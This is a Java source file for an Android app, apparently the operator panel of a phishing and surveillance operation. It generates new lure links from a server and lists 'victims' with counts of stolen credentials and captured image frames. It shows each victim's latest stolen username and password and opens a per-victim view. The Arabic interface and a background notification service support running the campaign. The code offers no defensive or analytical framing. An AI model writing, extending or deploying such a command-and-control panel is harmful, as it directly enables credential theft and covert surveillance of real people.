package com.panel.c2;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class MainActivity extends AppCompatActivity {
    private static final String SERVER = "https://your-server.com";
    private final Handler ui = new Handler(Looper.getMainLooper());
    private LinearLayout listView;
    private TextView linkView;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(Color.parseColor("#0D0D0F"));
        root.setPadding(32, 32, 32, 32);

        Button newLink = new Button(this);
        newLink.setText("رابط جديد");
        newLink.setBackgroundColor(Color.parseColor("#0A84FF"));
        newLink.setTextColor(Color.WHITE);
        newLink.setOnClickListener(v -> generateLink());
        root.addView(newLink);

        linkView = new TextView(this);
        linkView.setTextColor(Color.WHITE);
        linkView.setTextSize(14);
        linkView.setPadding(0, 24, 0, 24);
        linkView.setTextIsSelectable(true);
        root.addView(linkView);

        Button refresh = new Button(this);
        refresh.setText("تحديث");
        refresh.setBackgroundColor(Color.parseColor("#34C759"));
        refresh.setTextColor(Color.WHITE);
        refresh.setOnClickListener(v -> loadVictims());
        root.addView(refresh);

        ScrollView scroll = new ScrollView(this);
        scroll.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.MATCH_PARENT));
        listView = new LinearLayout(this);
        listView.setOrientation(LinearLayout.VERTICAL);
        scroll.addView(listView);
        root.addView(scroll);

        setContentView(root);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this,
                    Manifest.permission.POST_NOTIFICATIONS)
                    != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(this,
                        new String[]{Manifest.permission.POST_NOTIFICATIONS}, 100);
            }
        }

        Intent svc = new Intent(this, NotifService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(svc);
        } else {
            startService(svc);
        }

        loadVictims();
    }

    private void generateLink() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/newlink");
                JSONObject j = new JSONObject(resp);
                String url = j.getString("url");
                ui.post(() -> linkView.setText("الرابط:\n" + url));
            } catch (Exception e) {
                ui.post(() -> linkView.setText("خطأ: " + e.getMessage()));
            }
        }).start();
    }

    private void loadVictims() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victims");
                JSONArray arr = new JSONArray(resp);
                ui.post(() -> renderVictims(arr));
            } catch (Exception e) {
                ui.post(() -> {
                    listView.removeAllViews();
                    TextView t = new TextView(this);
                    t.setText("خطأ: " + e.getMessage());
                    t.setTextColor(Color.parseColor("#FF4444"));
                    listView.addView(t);
                });
            }
        }).start();
    }

    private void renderVictims(JSONArray arr) {
        listView.removeAllViews();
        try {
            for (int i = 0; i < arr.length(); i++) {
                JSONObject v = arr.getJSONObject(i);
                String id = v.getString("id");
                int creds = v.getInt("credsCount");
                int frames = v.getInt("framesCount");

                LinearLayout card = new LinearLayout(this);
                card.setOrientation(LinearLayout.VERTICAL);
                card.setPadding(48, 48, 48, 48);
                card.setBackgroundColor(Color.parseColor("#1C1C1E"));

                LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT,
                        ViewGroup.LayoutParams.WRAP_CONTENT);
                lp.setMargins(0, 0, 0, 32);
                card.setLayoutParams(lp);

                TextView title = new TextView(this);
                title.setText("ID: " + id + "\nبيانات: " + creds + " | صور: " + frames);
                title.setTextColor(Color.WHITE);
                title.setTextSize(15);
                card.addView(title);

                if (v.has("lastCred") && !v.isNull("lastCred")) {
                    TextView c = new TextView(this);
                    JSONObject lc = v.getJSONObject("lastCred");
                    c.setText("👤 " + lc.optString("u", "-") + "  🔑 " + lc.optString("p", "-"));
                    c.setTextColor(Color.parseColor("#FFAA00"));
                    c.setTextSize(13);
                    c.setPadding(0, 16, 0, 0);
                    card.addView(c);
                }

                Button open = new Button(this);
                open.setText("عرض الضحايا");
                open.setBackgroundColor(Color.parseColor("#0A84FF"));
                open.setTextColor(Color.WHITE);
                open.setOnClickListener(x -> {
                    Intent i2 = new Intent(MainActivity.this, VictimActivity.class);
                    i2.putExtra("id", id);
                    startActivity(i2);
                });
                card.addView(open);

                listView.addView(card);
            }
        } catch (Exception e) { e.printStackTrace(); }
    }

    private String httpGet(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        BufferedReader r = new BufferedReader(
                new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }
}